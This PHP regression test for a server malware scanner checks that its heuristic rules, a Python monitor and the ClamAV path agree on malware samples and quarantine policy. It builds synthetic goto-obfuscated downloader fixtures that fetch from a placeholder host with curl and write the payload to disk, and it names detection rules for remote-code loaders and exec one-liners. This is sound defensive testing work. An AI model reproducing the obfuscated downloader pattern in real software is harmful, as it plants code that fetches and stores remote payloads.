<?php
/**
 * A scan on a server with ClamAV skipped 26 of 27 rules (SERV-73).
 *
 * With ClamAV installed the pattern engine never runs. The ClamAV walk ran our
 * rules beside it, but with a switch that skipped every row of
 * Heuristics::rules() except one, so a finished scan called an account clean
 * with goto downloaders in it that Heuristics::evaluate() names at once. Every
 * test called evaluate() directly, which is why none of them noticed. The
 * monitor knew 20 of the rows. Files named .php0, .php8 and .pht were opened
 * by neither.
 *
 * Every row is asked here for the same sample in all three places, and a row
 * with no sample fails. The real scans (clamd, clamscan, no ClamAV) and a real
 * monitor are tests/probes/probe_detection_gaps.sh.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
$samples = require __DIR__ . '/fixtures/rule_samples.php';

$rows = [];
foreach (Heuristics::rules() as $r) { $rows[$r['name']] = $r; }
t_eq([], array_values(array_diff(array_keys($rows), array_keys($samples))), 'every rule has a sample');
t_eq([], array_values(array_diff(array_keys($samples), array_keys($rows))), 'and no sample is for a rule that is gone');

$cases = [];
foreach ($samples as $name => [$rel, $c, $sev]) {
    $path = '/home/a/' . $rel;
    t_ok(Heuristics::shouldInspect($path, strlen($c)), "$name: its sample is opened by the scan");
    $h = Heuristics::evaluate($path, $c);
    t_eq([$name, $sev], [$h['name'] ?? null, $h['severity'] ?? null], "$name: found without ClamAV");
    $k = Heuristics::evaluate($path, $c, true);
    t_eq([$name, $sev], [$k['name'] ?? null, $k['severity'] ?? null], "$name: found, and named the same, with ClamAV");
    // Changed on purpose (SERV-86, 543bb1c): a TwoSigns rule acts in every
    // engine, the ClamAV scan included, when its two signs are there; the
    // samples of request_to_exec_oneliner, remote_code_loader and
    // eval_decoded_payload have them. Before, every rule outside the list
    // below only reported with ClamAV.
    $acts = in_array($name, ['kit_upload_stub', 'goto_flattened_dropper', 'dropin_decrypt_eval', 'blockchain_payload_eval', 'key_gated_uploader'], true)
         || (TwoSigns::applies($name) && TwoSigns::decide($path, $c)['act']);
    t_eq(!$acts, $k['report_only'] ?? null, "$name: " . ($acts ? 'acts' : 'only reports') . ' in a scan with ClamAV');
    $cases[] = [$path, base64_encode($c), $name, $sev];
}

// A rule that only reports must not stand in front of one that acts.
$both = str_replace('<?php', '<?php ', $samples['kit_upload_stub'][1]) . substr($samples['self_deleting_script'][1], 5);
$k = Heuristics::evaluate('/home/a/public_html/inc/b.php', $both, true);
t_eq(['kit_upload_stub', false], [$k['name'], $k['report_only']], 'a high rule that acts beats a critical one that only reports');
t_ok(in_array('self_deleting_script', $k['also'], true), 'and the other is still named');

// ── Names that run as PHP ────────────────────────────────────────────────────
foreach (['php', 'php0', 'php5', 'php8', 'php56', 'php81', 'pht', 'phtml', 'phps', 'PHP8'] as $e) {
    t_ok(Heuristics::shouldInspect("/home/a/public_html/index.$e", 10), ".$e is read as PHP");
}
foreach (['php.bak', 'phpx', 'php123', 'txt'] as $e) {
    t_ok(!Heuristics::shouldInspect("/home/a/public_html/index.$e", 10), ".$e is not");
}

// ── The goto rule ────────────────────────────────────────────────────────────
$dl = function (string $open, string $tail = ''): string {
    return $open . 'goto kW3xT; vB9qL: $c = curl_init($u); goto mZ2pR; kW3xT: $u = "http://x.invalid/a"; goto vB9qL; '
         . 'tY7nD: file_put' . '_contents("/nonexistent/x", $r); goto eH4sJ; mZ2pR: $r = curl_' . 'exec($c); goto tY7nD; eH4sJ: ' . $tail;
};
$G = [
    ['a comment before the first jump',   $dl("<?php /* cache */\n"), true],
    ['a call before the first jump',      $dl("<?php\nerror_reporting(0);\n"), true],
    ['the opening 4.40.1 knew',           '<?php goto Xa1b2; Xa1b2: $u = 1;', true],
    ['an ordinary retry loop',            "<?php\n\$n = 0;\nretry:\n\$c = curl_init(\$u);\n\$r = curl_" . "exec(\$c);\nif (!\$r && \$n++ < 3) { goto retry; }\nfile_put" . "_contents(\$f, \$r);\n", false],
    ['named steps in camel case',         "<?php \$i = 0; goto nextItem; nextItem: \$r = curl_" . "exec(\$c); goto done; done: file_put" . "_contents(\$f, \$r);", false],
    ['a scrambled commercial module',     $dl("<?php if (!defined('WHMCS')) { die(); }\n"), false],
    ['a scrambled commercial class',      $dl('<?php class Zz_License {}' . "\n"), false],
    ['jumps with no download',            '<?php echo 1; goto kW3xT; kW3xT: goto vB9qL; vB9qL: goto mZ2pR; mZ2pR: goto tY7nD; tY7nD: echo 2;', false],
];
foreach ($G as $i => [$what, $c, $want]) {
    $h = Heuristics::evaluate('/home/a/public_html/inc/g.php', $c, true);
    t_eq($want ? 'goto_flattened_dropper' : null, $h['name'] ?? null, 'goto rule, ' . $what . ': ' . ($want ? 'found' : 'left alone'));
    $cases[] = ['/home/a/public_html/inc/g.php', base64_encode($c), $want ? 'goto_flattened_dropper' : null, $want ? 'critical' : null];
}

// ── The monitor, on the same bytes ───────────────────────────────────────────
$py = null;
foreach ([$ctx['repo'] . '/python/python.exe', 'python3', 'python'] as $cand) {
    if (strpos($cand, '/') !== false && !is_file($cand)) { continue; }
    $o = []; $rc = 1; @exec(escapeshellarg($cand) . ' -c "print(1)" 2>&1', $o, $rc);
    if ($rc === 0) { $py = $cand; break; }
}
t_ok($py !== null, 'a Python to run the monitor with');
$jf = $ctx['sandbox'] . '/cases.json';
file_put_contents($jf, json_encode($cases));
file_put_contents($ctx['sandbox'] . '/m.py', <<<'PY'
import sys, os, json, base64, importlib.util
os.environ['SG_ROOT'] = sys.argv[3]
s = importlib.util.spec_from_file_location('m', sys.argv[1]); m = importlib.util.module_from_spec(s); s.loader.exec_module(m)
out = {'rules': [r[0] for r in m.HEUR], 'report': sorted(m.MONITOR_REPORT), 'hits': []}
for p, c, n, sev in json.load(open(sys.argv[2])):
    h = m.heuristic(p, base64.b64decode(c)) if m.interesting(p) else ('not opened', None)
    out['hits'].append(list(h) if h else [None, None])
out['names'] = [m.interesting('/home/a/public_html/index.' + e) for e in ('php', 'php0', 'php8', 'php81', 'pht', 'PHP8')]
print('JSON' + json.dumps(out))
PY
);
$o = [];
exec(escapeshellarg($py) . ' ' . escapeshellarg($ctx['sandbox'] . '/m.py') . ' ' . escapeshellarg($ctx['repo'] . '/backend/daemon/monitor.py')
     . ' ' . escapeshellarg($jf) . ' ' . escapeshellarg($ctx['sandbox']) . ' 2>&1', $o);
$m = json_decode(substr((string) end($o), 4), true);
t_ok(is_array($m), 'the monitor answered: ' . substr((string) end($o), 0, 120));
t_eq(array_column(Heuristics::rules(), 'name'), $m['rules'] ?? null, 'the monitor has every row, in the same order');
foreach ($cases as $i => [$p, , $n, $sev]) {
    t_eq([$n, $sev], $m['hits'][$i] ?? null, 'the monitor agrees: ' . ($n ?? 'nothing') . ' at ' . basename($p) . " (#$i)");
}
t_eq(array_fill(0, 6, true), $m['names'] ?? null, 'and it opens the same names');

// ── What a scan does with them ───────────────────────────────────────────────
$R = str_replace('\\', '/', $ctx['sandbox']) . '/home/acct';
Database::setSetting('auto_quarantine', '1');
Database::setSetting('policy_high_action', 'delete');
$job = (int) Database::insert('scan_jobs', ['scan_type' => 'full', 'status' => 'running', 'started_at' => time(), 'scan_path' => $R]);
$kc = new ReflectionMethod(Scanner::class, 'kitCheck');
if (PHP_VERSION_ID < 80100) { $kc->setAccessible(true); }
$sc = new Scanner();
$walk = function (string $rel, string $c) use ($R, $kc, $sc, $job): array {
    @mkdir(dirname("$R/$rel"), 0777, true);
    file_put_contents("$R/$rel", $c);
    $kc->invoke($sc, "$R/$rel", $job);
    return (array) Database::fetchOne('SELECT * FROM threats WHERE file_path=? ORDER BY id DESC LIMIT 1', ["$R/$rel"]);
};
$learned = count(LearnedSignatures::all());
foreach (['duplicated_core_dir', 'role_injection', 'hidden_payload_stash'] as $n) {
    [$rel, $c] = $samples[$n];
    $t = $walk($rel, $c);
    t_eq('SG.WP.' . $n, $t['threat_name'] ?? null, "ClamAV walk: $n is recorded under its own name");
    t_eq($c, (string) @file_get_contents("$R/$rel"), "$n: and the file is still there, unchanged, with the policy set to delete");
    t_eq('flagged: report only', $t['action_taken'] ?? null, "$n: the row says so");
    $r = $sc->applyThreatPolicy("$R/$rel", (int) $t['id'], (string) $t['severity'], (string) $t['threat_name'], $job);
    t_eq('flagged', $r['action'], "$n: and contain-active does not act on it later by its name");
    t_ok(is_file("$R/$rel"), "$n: still there");
}
t_eq($learned, count(LearnedSignatures::all()), 'nothing was learned from a finding that only reports');

$t = $walk('public_html/inc/index.php0', $samples['goto_flattened_dropper'][1]);
t_eq('quarantined', $t['status'] ?? null, 'a goto downloader named index.php0 is quarantined, though the policy says delete');
t_ok(is_file((string) ($t['quarantine_path'] ?? '')), 'with a copy that can be put back');
t_ok(!is_file("$R/public_html/inc/index.php0"), 'and it is gone from the site');
